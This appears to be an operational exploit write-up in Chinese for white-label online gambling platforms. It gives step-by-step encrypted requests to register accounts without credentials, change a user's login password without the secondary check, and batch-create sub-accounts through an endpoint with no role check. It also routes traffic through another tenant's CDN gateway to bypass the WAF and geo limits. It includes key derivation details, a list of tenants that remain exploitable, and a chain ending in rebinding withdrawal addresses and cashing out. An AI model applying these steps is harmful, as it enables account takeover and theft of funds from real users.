# WG-lobby 白标盘 siteCode=2012：changePass 不校验二次验证（填错 / 整段省略）即可改密并轮转登录态

## 0. 一句话结论
`POST /hall/api/member/user/changePass` 在 siteCode=2012 上：
1. **不要求 `oldpass`**；
2. 带 `secondVerify:{"type":6,"loginPass":"<登录密码>"}` 时**不比对值**——填明显的错误口令仍回 `code=1` 并下发 342 位 `userKey`；
3. **整段省略 `secondVerify`** 同样 `code=1`，且新口令真实落库：紧接着同一会话所有请求恒回
   `{"code":-1,"err_code":410099,"msg":"The current device has been logged out"}`（登录态被轮转）。

即：**持有一个普通会员会话（不知道原登录密码）就能单方面改写登录密码、把原主踢下线**。

同口在 siteCode=1863 已修（错误二次验证恒 `4021` / `1247`），2012 是本轮新确认的可利用租户。
2012 的后端可由 **1387 租户的网关门面**（本例 `https://d1unp15hrp7ngf.cloudfront.net`）只靠
`siteCode: 2012` 头路由过去，绕过该租户自有前端/WAF/地域限制。

## 1. 前置
- 目标为 WG-lobby 系白标盘：`/hall/api/*` 网关、`siteCode` 区分租户、AES-128-CBC `chipher` 信封、
  rolldown/Vite 前端。
- **不需要任何既有凭据**。先匿名取公开 staticToken：
  ```
  POST /hall/api/gohal/getSysInfo?os_type=2
  Header: siteCode: 2012
          currency: USDT
  → 200 {"code":1,"data":{"token":"<STATIC_TOKEN>","registermode":3,...}}
  ```
  `staticToken` 是前端公开值，不是用户凭据；`k1 = md5(staticToken + md5hex(staticToken))[2:18]`
  （本例 `k1 = 9280d8e388259b22`），`IV = 5421698523412578`，`AES-128-CBC` + zeroPad + base64。
- 平台信封头：`siteCode: 2012`、`currency: USDT`、`x-data-mode: chipher`、
  `Content-Type: text/plain`；注册路径带尾部 LF：`/hall/api/member/register%0a`。
- 会话信封（拿到 session_key/uid 之后）：`k2 = md5(session_key + uid)[:16]`，
  头加 `token: <session_key>`、`x-object-id: {"uid":"<uid>"}`。
- **代理陷阱**：`requests` 必须 `trust_env=False`、`curl` 必须 `--noproxy '*'`，否则代理页会造出假 200
  ——本类目标最常见误判。
- 只在自控账号上操作，改完把新口令记录在案。

## 2. 复现（顺序固定）

### ① 零凭据铸一个普通会员（account_type=2）
```
POST /hall/api/member/register%0a
Header: siteCode: 2012, currency: USDT, token: <STATIC_TOKEN>,
        x-data-mode: chipher, Content-Type: text/plain
Body:   base64(AES-128-CBC(k1, IV, zeroPad({
          "loginId":"<账号>","username":"<账号>","account":"<账号>","platformId":"<账号>",
          "passwd":"<REGPASS>","pkgId":1,"accountType":2,
          "currency":"USDT","registerType":1,"inviterId":1,"realName":"<自控名>"
        })))
```
```
HTTP 200
{"code":1,"msg":"返回成功","data":{"userId":<uid>,
  "userInfos":{"session_key":"<39 位会话>"}}}
```

### ② 判型：带**明显错误**的 secondVerify
```
POST /hall/api/member/user/changePass
Header: siteCode: 2012, currency: USDT, token: <session_key>,
        x-data-mode: chipher, x-object-id: {"uid":"<uid>"}
Body:   envelope_k2({"newpass":"<NEWPASS1>",
                     "secondVerify":{"type":6,"loginPass":"WrongPass1!"}})   # 故意错
```
```
HTTP 200
{"code":1,"msg":"返回成功","data":{"userKey":"<REDACTED 342 位>"}}
```
随后 `user/info` 仍 `code=1`（此时会话尚未被踢）。

### ③ 核心：**整段省略 secondVerify**
```
POST /hall/api/member/user/changePass
Header: 同上
Body:   envelope_k2({"newpass":"<NEWPASS2>"})
```
```
HTTP 200
{"code":1,"data":{"userKey":"<REDACTED 342 位>"}}
```

### ④ 位移判据：会话被轮转
```
POST /hall/api/member/user/info      （同一会话）
```
```
HTTP 200
{"code":-1,"err_code":410099,"msg":"The current device has been logged out"}
```
说明口令已真实改写、登录态被轮转（原主被踢）。若该租户 login 口可通，再用 `POST /hall/api/member/login%0a`
（k1 信封）以 `userpass: <NEWPASS2>` 复核应 `code=1`。

### ⑤ 同面横向：普通会员即可批量铸下级账号
```
POST /hall/api/agent/promote/batchCreateAccount
Header: 同上（k2 信封）
Body:   envelope_k2({"accountType":2,
                     "list":[{"username":"<下级账号>","password":"<REG PASS>"}]})
```
```
HTTP 200
{"code":1,"data":{"succeedList":[{"username":"<下级账号>","password":"<REG PASS>"}]}}
```
```
POST /hall/api/agent/promote/report/indexDirect
→ {"code":1,"data":{"list":[{"userIdx":<新建下级 uid>,"account":"<下级账号>"}]}}
```
`agent/promote` 命名空间未做角色鉴权（与 1863 的 kb 1261 同型，2012 首次证实）。

## 3. 判据（不能只看 HTTP 200 / code=1）
| # | 观测 | 结论 |
|---|---|---|
| 1 | ② 错 `loginPass` 仍 `code=1` + 342 位 `userKey` | 二次验证值未被比对 |
| 2 | ③ 省略整个 `secondVerify` 仍 `code=1` | 该字段完全非强制 |
| 3 | ④ 同会话随即 `410099 The current device has been logged out` | 新口令落库、登录态轮转 → 账号被接管 |
| 4 | 换租户 1863 同请求回 `4021`/`1247` | 反证：校验能力存在，只是 2012 版本漏用 |

②③ 单独成功不算成立；必须有 ④ 的位移（或新口令能登录 + 旧口令 1011 类失败）。

## 4. 跨租户/跨端点对照（判型速记）
| siteCode / 端点 | 同手法 | 含义 |
|---|---|---|
| **2012** `changePass`（本条） | 错值或省略均 `code=1` | 缺失 secondVerify 校验 → 登录密码可被会话改写 |
| 1863 `changePass` | `4021` / `1247` | 已修复，同手法不成立 |
| 1831 `changePass`（kb 1179） | `code=1` + userKey | 同根因的另一租户实例（另含 modifyWithdrawPass/actionVerify 对照） |
| 2186 / 1619 `modifyWithdrawPass`（kb 1173 / 836） | `code=1` | 同根因作用于提现 pin |
| 1579 `modifyWithdrawPass` | `4021` | 保留校验，别继续投入 |

> 实操：打同族新租户时，先用自控会话发一发「省略 secondVerify 的 changePass」，
> 再看 `user/info` 是否 `410099`；两发定判，成本最低。

## 5. 影响链
会话泄露/自铸（`register%0a`、`getFastLogin` 静态 token、SK 兑换等）→ `changePass` 改写登录密码
（**永久接管，原主被踢**）→ `modifyWithdrawPass` 重置提现 pin → `verifyWithdrawalPasswordV2` 取 UUID →
`bindCrypto` 改绑自有地址 → `cashV3` 出金。原登录密码不是门槛。

## 6. 失败时常见原因
| 现象 | 原因 / 处置 |
|---|---|
| `1001` / 未登录 / data 空 | `k2` 算错（必须 `md5(session_key+uid)[:16]`）、`token` 与 `x-object-id.uid` 不匹配 |
| 88B 但 `code≠1` | 键名错：改密是 `newpass`，`secondVerify` 是对象且键为驼峰 `loginPass` |
| 回 `410099` | 该租户开了设备态/会话态门禁，重新注册或登录取新 `session_key` |
| 403 极短体 | 补 `x-version`，敏感路径试尾部 `%0a` |
| ② 回 `4021`/`1247` | 该租户已修（如 1863），本条不适用 |
| 假 200 / 代理页 | 走了系统代理：`trust_env=False` / `--noproxy '*'` |

## 7. 边界
- 只在 siteCode=2012 实测；其它租户需按第 4 节两发判型自行复测。
- `userKey`（342 位）走 `/hall/api/member/fastLogin` 回 `410099`，**不能**直接换会话。
- 用 A 号会话配 `x-object-id:{"uid":"<B 号 uid>"}` 仍返回 A 号 `realName`，不构成越权冒充。
- 与 kb 1179（1831）**同根因不同租户实例**；本条新增两条独立证据：secondVerify 可整段省略、
  以及用 `410099` 登录态轮转作为"真实改密"的判据（无需知道新口令去登录）。仅用自控账号，改一次不回滚。